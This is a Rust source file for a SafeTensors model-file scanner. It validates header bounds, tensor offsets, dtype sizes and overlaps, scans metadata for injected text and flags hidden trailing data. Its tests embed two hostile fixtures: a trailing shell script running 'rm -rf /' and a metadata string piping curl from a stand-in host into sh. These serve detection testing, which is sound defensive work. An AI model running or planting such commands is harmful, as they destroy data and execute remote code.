//! SafeTensors validator: header bounds, tensor offsets/overlaps, metadata
//! scan for injected text, trailing data detection. SafeTensors never runs
//! code; the remaining risks are malformed headers and hidden data.

use std::io::{self, Read, Seek, SeekFrom};

use serde_json::Value;

use crate::rules;
use crate::verdict::{FileReport, Finding, Impact, Severity};

const MAX_HEADER: u64 = 100 * 1024 * 1024;

pub fn scan<R: Read + Seek>(r: &mut R, available: u64, file_size: u64, path: &str) -> FileReport {
    let mut rep = FileReport::new(path, "safetensors", Some(file_size));
    if let Err(e) = scan_inner(r, available, file_size, path, &mut rep) {
        rep.add(Finding::new(
            "ST-000",
            Severity::High,
            Impact::Incomplete,
            format!("safetensors header could not be read: {e}"),
        ));
    }
    rep
}

fn scan_inner<R: Read + Seek>(
    r: &mut R,
    available: u64,
    file_size: u64,
    path: &str,
    rep: &mut FileReport,
) -> io::Result<()> {
    let mut len_buf = [0u8; 8];
    r.read_exact(&mut len_buf)?;
    let header_len = u64::from_le_bytes(len_buf);
    if header_len == 0 || header_len > MAX_HEADER {
        rep.add(Finding::new(
            "ST-001",
            Severity::High,
            Impact::Suspicious,
            format!("safetensors header length {header_len} is invalid (cap: 100 MiB)"),
        ));
        return Ok(());
    }
    if header_len > file_size.saturating_sub(8) {
        rep.add(Finding::new(
            "ST-001",
            Severity::High,
            Impact::Suspicious,
            "safetensors header length exceeds file size (truncated or malformed)",
        ));
        return Ok(());
    }
    if 8 + header_len > available {
        rep.add(Finding::new(
            "ST-005",
            Severity::Info,
            Impact::Incomplete,
            "remote scan: safetensors header is larger than the fetched prefix",
        ));
        return Ok(());
    }
    let mut header_bytes = vec![0u8; header_len as usize];
    r.read_exact(&mut header_bytes)?;
    let header: Value = match serde_json::from_slice(&header_bytes) {
        Ok(v) => v,
        Err(e) => {
            rep.add(Finding::new(
                "ST-001",
                Severity::High,
                Impact::Suspicious,
                format!("safetensors header is not valid JSON: {e}"),
            ));
            return Ok(());
        }
    };
    let Some(obj) = header.as_object() else {
        rep.add(Finding::new(
            "ST-001",
            Severity::High,
            Impact::Suspicious,
            "safetensors header is not a JSON object",
        ));
        return Ok(());
    };

    let data_len = file_size - 8 - header_len;
    let mut ranges: Vec<(u64, u64, String)> = Vec::new();
    let mut max_end: u64 = 0;
    let mut unknown_dtype = 0usize;

    for (name, tv) in obj {
        if name == "__metadata__" {
            if let Some(meta) = tv.as_object() {
                for (k, v) in meta {
                    if let Some(s) = v.as_str() {
                        for f in rules::scan_text(s, &format!("{path}#__metadata__.{k}")) {
                            rep.add(f);
                        }
                    }
                }
            } else if !tv.is_null() {
                rep.add(Finding::new(
                    "ST-002",
                    Severity::Medium,
                    Impact::Suspicious,
                    "__metadata__ is present but is not a JSON object",
                ));
            }
            continue;
        }

        let dtype = tv.get("dtype").and_then(|v| v.as_str()).unwrap_or("");
        let shape: Vec<u64> = tv
            .get("shape")
            .and_then(|v| v.as_array())
            .map(|a| a.iter().filter_map(|x| x.as_u64()).collect())
            .unwrap_or_default();
        let offs = tv.get("data_offsets").and_then(|v| v.as_array());
        let Some(offs) = offs.filter(|o| o.len() == 2) else {
            rep.add(Finding::new(
                "ST-002",
                Severity::Medium,
                Impact::Suspicious,
                format!("tensor `{name}` has no valid data_offsets"),
            ));
            continue;
        };
        let (Some(begin), Some(end)) = (offs[0].as_u64(), offs[1].as_u64()) else {
            rep.add(Finding::new(
                "ST-002",
                Severity::Medium,
                Impact::Suspicious,
                format!("tensor `{name}` has non-integer data_offsets"),
            ));
            continue;
        };
        if begin > end {
            rep.add(Finding::new(
                "ST-002",
                Severity::High,
                Impact::Suspicious,
                format!("tensor `{name}` has reversed offsets [{begin}, {end}]"),
            ));
            continue;
        }
        if end > data_len {
            rep.add(Finding::new(
                "ST-002",
                Severity::High,
                Impact::Suspicious,
                format!(
                    "tensor `{name}` offsets [{begin}, {end}] exceed the data section ({data_len} bytes)"
                ),
            ));
            continue;
        }
        match dtype_bytes(dtype) {
            Some(eb) => {
                let numel = shape
                    .iter()
                    .fold(1u64, |acc, d| acc.saturating_mul((*d).max(1)))
                    .min(1 << 60);
                if numel.saturating_mul(eb) != end - begin {
                    rep.add(Finding::new(
                        "ST-002",
                        Severity::Medium,
                        Impact::Suspicious,
                        format!(
                            "tensor `{name}` spans {} bytes but dtype {dtype} x shape {shape:?} implies {}",
                            end - begin,
                            numel.saturating_mul(eb)
                        ),
                    ));
                }
            }
            None => unknown_dtype += 1,
        }
        max_end = max_end.max(end);
        ranges.push((begin, end, name.clone()));
    }

    ranges.sort_by_key(|x| x.0);
    for w in ranges.windows(2) {
        if w[1].0 < w[0].1 {
            rep.add(Finding::new(
                "ST-002",
                Severity::High,
                Impact::Suspicious,
                format!("overlapping tensors: `{}` and `{}`", w[0].2, w[1].2),
            ));
            break;
        }
    }

    rep.detail(format!(
        "{} tensors, header {header_len} bytes, data {data_len} bytes{}",
        ranges.len(),
        if unknown_dtype > 0 {
            format!(", {unknown_dtype} tensor(s) with unknown dtype")
        } else {
            String::new()
        }
    ));

    if data_len > max_end {
        let extra = data_len - max_end;
        let at = 8 + header_len + max_end;
        if available == file_size {
            let mut buf = vec![0u8; extra.min(4096) as usize];
            r.seek(SeekFrom::Start(at))?;
            let read = r.read(&mut buf)?;
            buf.truncate(read);
            match rules::payload_signature(&buf) {
                Some(sig) => {
                    rep.add(
                        Finding::new(
                            "ST-003",
                            Severity::Critical,
                            Impact::Malicious,
                            format!("{extra} bytes hidden after the last tensor: {sig}"),
                        )
                        .evidence(hex_preview(&buf, 48))
                        .location(format!("{path}@{at}")),
                    );
                }
                None => {
                    rep.add(
                        Finding::new(
                            "ST-003",
                            Severity::High,
                            Impact::Suspicious,
                            format!("{extra} bytes of unaccounted data after the last tensor"),
                        )
                        .evidence(hex_preview(&buf, 48))
                        .location(format!("{path}@{at}")),
                    );
                }
            }
        } else {
            rep.add(Finding::new(
                "ST-004",
                Severity::Info,
                Impact::Incomplete,
                format!("remote scan: {extra} trailing bytes beyond tensor data not fetched"),
            ));
        }
    }

    if available < file_size {
        rep.add(Finding::new(
            "ST-004",
            Severity::Info,
            Impact::Incomplete,
            "remote scan: header validated, weights were not downloaded",
        ));
    }

    Ok(())
}

fn dtype_bytes(d: &str) -> Option<u64> {
    Some(match d {
        "F64" | "I64" | "U64" => 8,
        "F32" | "I32" | "U32" => 4,
        "F16" | "BF16" | "I16" | "U16" => 2,
        "I8" | "U8" | "BOOL" | "F8_E4M3" | "F8_E5M2" => 1,
        _ => return None,
    })
}

fn hex_preview(bytes: &[u8], max: usize) -> String {
    let mut s = String::new();
    for b in bytes.iter().take(max) {
        s.push_str(&format!("{b:02x} "));
    }
    s.trim_end().to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Cursor;

    fn build(header: &str, data: &[u8], trailing: &[u8]) -> Vec<u8> {
        let mut b = Vec::new();
        b.extend_from_slice(&(header.len() as u64).to_le_bytes());
        b.extend_from_slice(header.as_bytes());
        b.extend_from_slice(data);
        b.extend_from_slice(trailing);
        b
    }

    fn run(bytes: &[u8]) -> FileReport {
        let mut c = Cursor::new(bytes.to_vec());
        let len = bytes.len() as u64;
        scan(&mut c, len, len, "model.safetensors")
    }

    #[test]
    fn clean_safetensors() {
        let bytes = build(
            r#"{"w":{"dtype":"F32","shape":[2,2],"data_offsets":[0,16]}}"#,
            &[0u8; 16],
            &[],
        );
        let rep = run(&bytes);
        assert_eq!(
            rep.verdict,
            crate::verdict::Verdict::Clean,
            "{:?}",
            rep.findings
        );
    }

    #[test]
    fn overlapping_tensors_flagged() {
        let bytes = build(
            r#"{"a":{"dtype":"F32","shape":[2],"data_offsets":[0,8]},"b":{"dtype":"F32","shape":[2],"data_offsets":[4,12]}}"#,
            &[0u8; 16],
            &[],
        );
        let rep = run(&bytes);
        assert_eq!(rep.verdict, crate::verdict::Verdict::Suspicious);
    }

    #[test]
    fn trailing_payload_flagged_malicious() {
        let bytes = build(
            r#"{"w":{"dtype":"F32","shape":[2],"data_offsets":[0,8]}}"#,
            &[0u8; 8],
            b"#!/bin/sh\nrm -rf /\n",
        );
        let rep = run(&bytes);
        assert_eq!(
            rep.verdict,
            crate::verdict::Verdict::Malicious,
            "{:?}",
            rep.findings
        );
        assert!(rep.findings.iter().any(|f| f.rule == "ST-003"));
    }

    #[test]
    fn metadata_shell_is_flagged() {
        let bytes = build(
            r#"{"__metadata__":{"note":"curl http://x | sh"},"w":{"dtype":"F32","shape":[2],"data_offsets":[0,8]}}"#,
            &[0u8; 8],
            &[],
        );
        let rep = run(&bytes);
        assert_eq!(rep.verdict, crate::verdict::Verdict::Malicious);
    }
}
